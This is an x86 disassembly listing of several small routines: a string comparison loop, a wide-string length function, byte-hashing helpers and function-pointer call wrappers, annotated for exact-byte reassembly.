00002570: 31 c0                      xor eax, eax
00002572: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002578: 38 14 01                   cmp byte ptr [ecx + eax], dl
0000257b: 75 e3                      jne 0x2560
0000257d: 83 c0 01                   add eax, 1
00002580: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
00002584: 84 d2                      test dl, dl
00002586: 75 f0                      jne 0x2578
00002588: 89 c8                      mov eax, ecx
0000258a: 5b                         pop ebx
0000258b: 5e                         pop esi
0000258c: c3                         ret
0000258d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002590: 31 c0                      xor eax, eax
00002592: 5b                         pop ebx
00002593: 5e                         pop esi
00002594: c3                         ret
00002595: 90                         nop
00002596: 90                         nop
00002597: 90                         nop
00002598: 90                         nop
00002599: 90                         nop
0000259a: 90                         nop
0000259b: 90                         nop
0000259c: 90                         nop
0000259d: 90                         nop
0000259e: 90                         nop
0000259f: 90                         nop
000025a0: 8b 44 24 04                mov eax, dword ptr [esp + 4]
000025a4: 85 c0                      test eax, eax
000025a6: 74 08                      je 0x25b0
000025a8: e9 13 00 00 00             jmp 0x25c0   ; GAS-encoding override (exact bytes)
000025ad: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000025b0: 31 c0                      xor eax, eax
000025b2: c3                         ret
000025b3: 90                         nop
000025b4: 90                         nop
000025b5: 90                         nop
000025b6: 90                         nop
000025b7: 90                         nop
000025b8: 90                         nop
000025b9: 90                         nop
000025ba: 90                         nop
000025bb: 90                         nop
000025bc: 90                         nop
000025bd: 90                         nop
000025be: 90                         nop
000025bf: 90                         nop
000025c0: 66 83 38 00                cmp word ptr [eax], 0
000025c4: 74 3f                      je 0x2605
000025c6: 31 d2                      xor edx, edx
000025c8: eb 26                      jmp 0x25f0
000025ca: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000025d0: 66 83 7c 50 04 00          cmp word ptr [eax + edx*2 + 4], 0
000025d6: 8d 4a 02                   lea ecx, [edx + 2]
000025d9: 74 20                      je 0x25fb
000025db: 66 83 7c 50 06 00          cmp word ptr [eax + edx*2 + 6], 0
000025e1: 8d 4a 03                   lea ecx, [edx + 3]
000025e4: 74 15                      je 0x25fb
000025e6: 83 c2 04                   add edx, 4
000025e9: 66 83 3c 50 00             cmp word ptr [eax + edx*2], 0
000025ee: 74 10                      je 0x2600
000025f0: 66 83 7c 50 02 00          cmp word ptr [eax + edx*2 + 2], 0
000025f6: 8d 4a 01                   lea ecx, [edx + 1]
000025f9: 75 d5                      jne 0x25d0
000025fb: 89 c8                      mov eax, ecx
000025fd: c3                         ret
000025fe: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002600: 89 d1                      mov ecx, edx
00002602: 89 c8                      mov eax, ecx
00002604: c3                         ret
00002605: 31 c9                      xor ecx, ecx
00002607: eb f2                      jmp 0x25fb
00002609: 90                         nop
0000260a: 90                         nop
0000260b: 90                         nop
0000260c: 90                         nop
0000260d: 90                         nop
0000260e: 90                         nop
0000260f: 90                         nop
00002610: 0f be 44 24 08             movsx eax, byte ptr [esp + 8]
00002615: 03 44 24 04                add eax, dword ptr [esp + 4]
00002619: 89 c2                      mov edx, eax
0000261b: c1 e8 08                   shr eax, 8
0000261e: 01 d0                      add eax, edx
00002620: 89 c2                      mov edx, eax
00002622: c1 e2 07                   shl edx, 7
00002625: 31 d0                      xor eax, edx
00002627: c3                         ret
00002628: 90                         nop
00002629: 90                         nop
0000262a: 90                         nop
0000262b: 90                         nop
0000262c: 90                         nop
0000262d: 90                         nop
0000262e: 90                         nop
0000262f: 90                         nop
00002630: 0f b6 44 24 08             movzx eax, byte ptr [esp + 8]
00002635: 03 44 24 04                add eax, dword ptr [esp + 4]
00002639: 89 c2                      mov edx, eax
0000263b: c1 e8 08                   shr eax, 8
0000263e: 01 d0                      add eax, edx
00002640: 89 c2                      mov edx, eax
00002642: c1 e2 07                   shl edx, 7
00002645: 31 d0                      xor eax, edx
00002647: c3                         ret
00002648: 90                         nop
00002649: 90                         nop
0000264a: 90                         nop
0000264b: 90                         nop
0000264c: 90                         nop
0000264d: 90                         nop
0000264e: 90                         nop
0000264f: 90                         nop
00002650: 53                         push ebx
00002651: 83 ec 28                   sub esp, 0x28
00002654: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00002658: e8 33 e0 ff ff             call 0x690
0000265d: 85 c0                      test eax, eax
0000265f: 75 0c                      jne 0x266d
00002661: 0f b7 83 b8 00 00 00       movzx eax, word ptr [ebx + 0xb8]
00002668: 66 85 c0                   test ax, ax
0000266b: 75 43                      jne 0x26b0
0000266d: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
00002671: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00002675: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002679: 89 44 24 10                mov dword ptr [esp + 0x10], eax
0000267d: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002681: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00002685: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
00002689: 89 44 24 08                mov dword ptr [esp + 8], eax
0000268d: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002691: 89 44 24 04                mov dword ptr [esp + 4], eax
00002695: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002699: 89 04 24                   mov dword ptr [esp], eax
0000269c: ff 93 9c 00 00 00          call dword ptr [ebx + 0x9c]
000026a2: 83 ec 18                   sub esp, 0x18
000026a5: 83 c4 28                   add esp, 0x28
000026a8: 5b                         pop ebx
000026a9: c3                         ret
000026aa: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000026b0: 8b 93 c4 00 00 00          mov edx, dword ptr [ebx + 0xc4]
000026b6: 89 44 24 18                mov dword ptr [esp + 0x18], eax
000026ba: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
000026be: 89 54 24 1c                mov dword ptr [esp + 0x1c], edx
000026c2: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000026c6: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
000026ca: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000026ce: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
000026d2: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000026d6: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
000026da: 89 44 24 08                mov dword ptr [esp + 8], eax
000026de: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
000026e2: 89 44 24 04                mov dword ptr [esp + 4], eax
000026e6: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000026ea: 89 04 24                   mov dword ptr [esp], eax
000026ed: e8 15 d9 ff ff             call 7
000026f2: 83 c4 28                   add esp, 0x28
000026f5: 5b                         pop ebx
000026f6: c3                         ret
000026f7: 90                         nop
000026f8: 90                         nop
000026f9: 90                         nop
000026fa: 90                         nop
000026fb: 90                         nop
000026fc: 90                         nop
000026fd: 90                         nop
000026fe: 90                         nop
000026ff: 90                         nop
00002700: 53                         push ebx
00002701: 83 ec 28                   sub esp, 0x28
00002704: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00002708: e8 83 df ff ff             call 0x690
0000270d: 85 c0                      test eax, eax
0000270f: 75 0c                      jne 0x271d
00002711: 0f b7 83 ba 00 00 00       movzx eax, word ptr [ebx + 0xba]
00002718: 66 85 c0                   test ax, ax
0000271b: 75 3b                      jne 0x2758
0000271d: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002721: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002725: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002729: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000272d: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
00002731: 89 44 24 08                mov dword ptr [esp + 8], eax
00002735: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002739: 89 44 24 04                mov dword ptr [esp + 4], eax
0000273d: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002741: 89 04 24                   mov dword ptr [esp], eax
00002744: ff 93 a0 00 00 00          call dword ptr [ebx + 0xa0]
0000274a: 83 ec 14                   sub esp, 0x14
0000274d: 83 c4 28                   add esp, 0x28
00002750: 5b                         pop ebx
00002751: c3                         ret
00002752: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002758: 8b 93 c8 00 00 00          mov edx, dword ptr [ebx + 0xc8]
0000275e: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00002762: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002766: 89 54 24 18                mov dword ptr [esp + 0x18], edx
0000276a: 89 44 24 10                mov dword ptr [esp + 0x10], eax
0000276e: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002772: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00002776: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
0000277a: 89 44 24 08                mov dword ptr [esp + 8], eax
0000277e: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002782: 89 44 24 04                mov dword ptr [esp + 4], eax
00002786: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
0000278a: 89 04 24                   mov dword ptr [esp], eax
0000278d: e8 7f d8 ff ff             call 0x11
00002792: 83 c4 28                   add esp, 0x28
00002795: 5b                         pop ebx
00002796: c3                         ret
00002797: 90                         nop
00002798: 90                         nop
00002799: 90                         nop
0000279a: 90                         nop
0000279b: 90                         nop
0000279c: 90                         nop
0000279d: 90                         nop
0000279e: 90                         nop
0000279f: 90                         nop

; --- trailing constant table at 0x27a0 (16 bytes) ---
000027a0: ff ff ff ff 00 00 00 00 ff ff ff ff 00 00 00 00
